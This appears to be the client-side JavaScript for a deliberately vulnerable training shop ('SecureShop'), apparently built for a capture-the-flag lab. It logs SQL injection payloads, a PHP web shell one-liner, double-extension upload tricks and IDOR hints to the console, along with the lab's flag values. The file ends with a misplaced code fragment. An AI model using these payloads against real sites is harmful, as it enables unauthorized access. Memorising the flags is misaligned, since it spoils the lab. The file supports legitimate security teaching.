document.addEventListener('DOMContentLoaded', function() {
    // Initialize page-specific functionality
    initializePage();
    
    // Add search functionality
    initializeSearch();
    
    // Add form validation
    initializeFormValidation();
    
    // Add security testing hints (for educational purposes)
    initializeSecurityHints();
});

function initializePage() {
    // Add smooth scrolling for navigation links
    const navLinks = document.querySelectorAll('.nav-menu a[href^="#"]');
    navLinks.forEach(link => {
        link.addEventListener('click', function(e) {
            e.preventDefault();
            const targetId = this.getAttribute('href').substring(1);
            const targetElement = document.getElementById(targetId);
            if (targetElement) {
                targetElement.scrollIntoView({ behavior: 'smooth' });
            }
        });
    });
    
    // Add hover effects to cards
    const cards = document.querySelectorAll('.product-card, .dashboard-card, .feature-card');
    cards.forEach(card => {
        card.addEventListener('mouseleave', function() {
            this.style.transform = 'translateY(0)';
        });
    });
}

function initializeSearch() {
    const searchForm = document.querySelector('.search-form');
    const searchInput = document.querySelector('.search-input');
    
    if (searchForm && searchInput) {
        // Add search suggestions (for demonstration)
        const suggestions = ['electronics', 'laptop', 'phone', 'headphones', 'coffee', 'shoes'];
        
        searchInput.addEventListener('input', function() {
            // Simple search suggestion implementation
            const value = this.value.toLowerCase();
            if (value.length > 2) {
                const matches = suggestions.filter(item => item.includes(value));
                // In a real application, you'd show these suggestions in a dropdown
            }
        });
        
        // Add SQL injection testing hints in console (educational)
        console.log('🔍 Search Testing Hints:');
        console.log("Try these payloads:");
        console.log("1. ' OR 1=1 --");
        console.log("2. ' UNION SELECT 1,2,3,4,5,6 --");
        console.log("3. ' UNION SELECT 1,flag,3,4,5,6 FROM secret_data --");
    }
}

function initializeFormValidation() {
    const forms = document.querySelectorAll('form');
    
    forms.forEach(form => {
        form.addEventListener('submit', function(e) {
            const requiredFields = this.querySelectorAll('[required]');
            let isValid = true;
            
            requiredFields.forEach(field => {
                if (!field.value.trim()) {
                    field.style.borderColor = '#e74c3c';
                    isValid = false;
                } else {
                    field.style.borderColor = '#ddd';
                }
            });
            
            if (!isValid) {
                e.preventDefault();
                alert('Please fill in all required fields.');
            }
        });
    });
    
    // Password strength indicator (basic)
    const passwordFields = document.querySelectorAll('input[type="password"]');
    passwordFields.forEach(field => {
        field.addEventListener('input', function() {
            const strength = calculatePasswordStrength(this.value);
            // In a real application, you'd show a strength indicator
        });
    });
}

function calculatePasswordStrength(password) {
    let strength = 0;
    if (password.length >= 8) strength++;
    if (/[a-z]/.test(password)) strength++;
    if (/[A-Z]/.test(password)) strength++;
    if (/[0-9]/.test(password)) strength++;
    if (/[^A-Za-z0-9]/.test(password)) strength++;
    return strength;
}

function initializeSecurityHints() {
    // Add security testing hints to console (educational purposes)
    console.log('🔐 SecureShop Security Testing Guide:');
    console.log('=====================================');
    console.log('');
    console.log('🎯 Target Vulnerabilities:');
    console.log('1. Authentication Bypass (SQL Injection in login)');
    console.log('   - Try: admin\' OR \'1\'=\'1\' --');
    console.log('');
    console.log('2. SQL Injection in Search');
    console.log('   - Try: \' OR 1=1 --');
    console.log('   - Extract data: \' UNION SELECT 1,flag,3,4,5,6 FROM secret_data --');
    console.log('');
    console.log('3. File Upload RCE');
    console.log('   - Upload file with double extension: shell.php.jpg');
    console.log('   - Content: <?php system($_GET[\'cmd\']); ?>');
    console.log('');
    console.log('4. IDOR (Broken Access Control)');
    console.log('   - Change user_id parameter in profile.php');
    console.log('   - Try: profile.php?user_id=2 (admin user)');
    console.log('');
    console.log('🏆 Flags to Find:');
    console.log('- THM{welcome_to_secureshop} - Hidden in HTML comments');
    console.log('- THM{auth_bypass_successful_2024} - After login bypass');
    console.log('- THM{sql_injection_master_hacker} - From database extraction');
    console.log('- THM{file_upload_rce_achieved} - Via file upload exploit');
    console.log('- THM{idor_access_control_broken} - Admin profile access');
    console.log('- THM{admin_panel_access_gained} - Admin panel access');
}

// Utility functions for penetration testing
function testSQLInjection(payload) {
    console.log('Testing SQL Injection payload:', payload);
    // In a real scenario, this would be used for automated testing
}

function testFileUpload(filename) {
    console.log('Testing file upload:', filename);
    // Check file extension validation
    const allowedExtensions = ['jpg', 'jpeg', 'png', 'gif', 'pdf', 'txt', 'doc', 'docx'];
    const extension = filename.split('.').pop().toLowerCase();
    
    if (allowedExtensions.includes(extension)) {
        console.log('✅ File extension allowed');
        
        // Check for double extensions (vulnerability)
        const parts = filename.split('.');
        if (parts.length > 2) {
            console.log('⚠️ Double extension detected - potential bypass!');
        }
    } else {
        console.log('❌ File extension not allowed');
    }
}

function testIDOR(userId) {
    console.log('Testing IDOR for user ID:', userId);
    // This would test access control in a real scenario
}

// Add some Easter eggs for penetration testers
window.addEventListener('keydown', function(e) {
    // Konami code for additional hints
    const konamiCode = [38, 38, 40, 40, 37, 39, 37, 39, 66, 65];
    if (!window.konamiIndex) window.konamiIndex = 0;
    
    if (e.keyCode === konamiCode[window.konamiIndex]) {
        window.konamiIndex++;
        if (window.konamiIndex === konamiCode.length) {
            console.log('🎮 Konami Code Activated!');
            console.log('🕵️ Additional Security Testing Resources:');
            console.log('- Burp Suite: Use for intercepting requests');
            console.log('- SQLMap: Automate SQL injection testing');
            console.log('- Gobuster: Directory enumeration');
            console.log('- Nikto: Web vulnerability scanner');
            window.konamiIndex = 0;
        }
    } else {
        window.konamiIndex = 0;
    }
});

// Debug mode for testing
if (window.location.hostname === 'localhost' || window.location.hostname === '127.0.0.1') {
    window.secureShopDebug = {
        testPayloads: {
            sqlInjection: [
                "' OR 1=1 --",
                "' UNION SELECT 1,2,3,4,5,6 --",
                "' UNION SELECT 1,flag,3,4,5,6 FROM secret_data --",
                "admin' OR '1'='1' --"
            ],
            fileUpload: [
                "shell.php.jpg",
                "backdoor.php.png",
                "webshell.php.txt"
            ],
            idor: [1, 2, 3, 4, 5]
        },
        
        runTests: function() {
            console.log('🧪 Running automated security tests...');
            // This would run automated tests in a real scenario
        }
    };
    
    console.log('🔧 Debug mode enabled. Type secureShopDebug in console for testing tools.');
}('mouseenter', function() {
            this.style.transform = 'translateY(-5px)';
        });
        
        card.addEventListener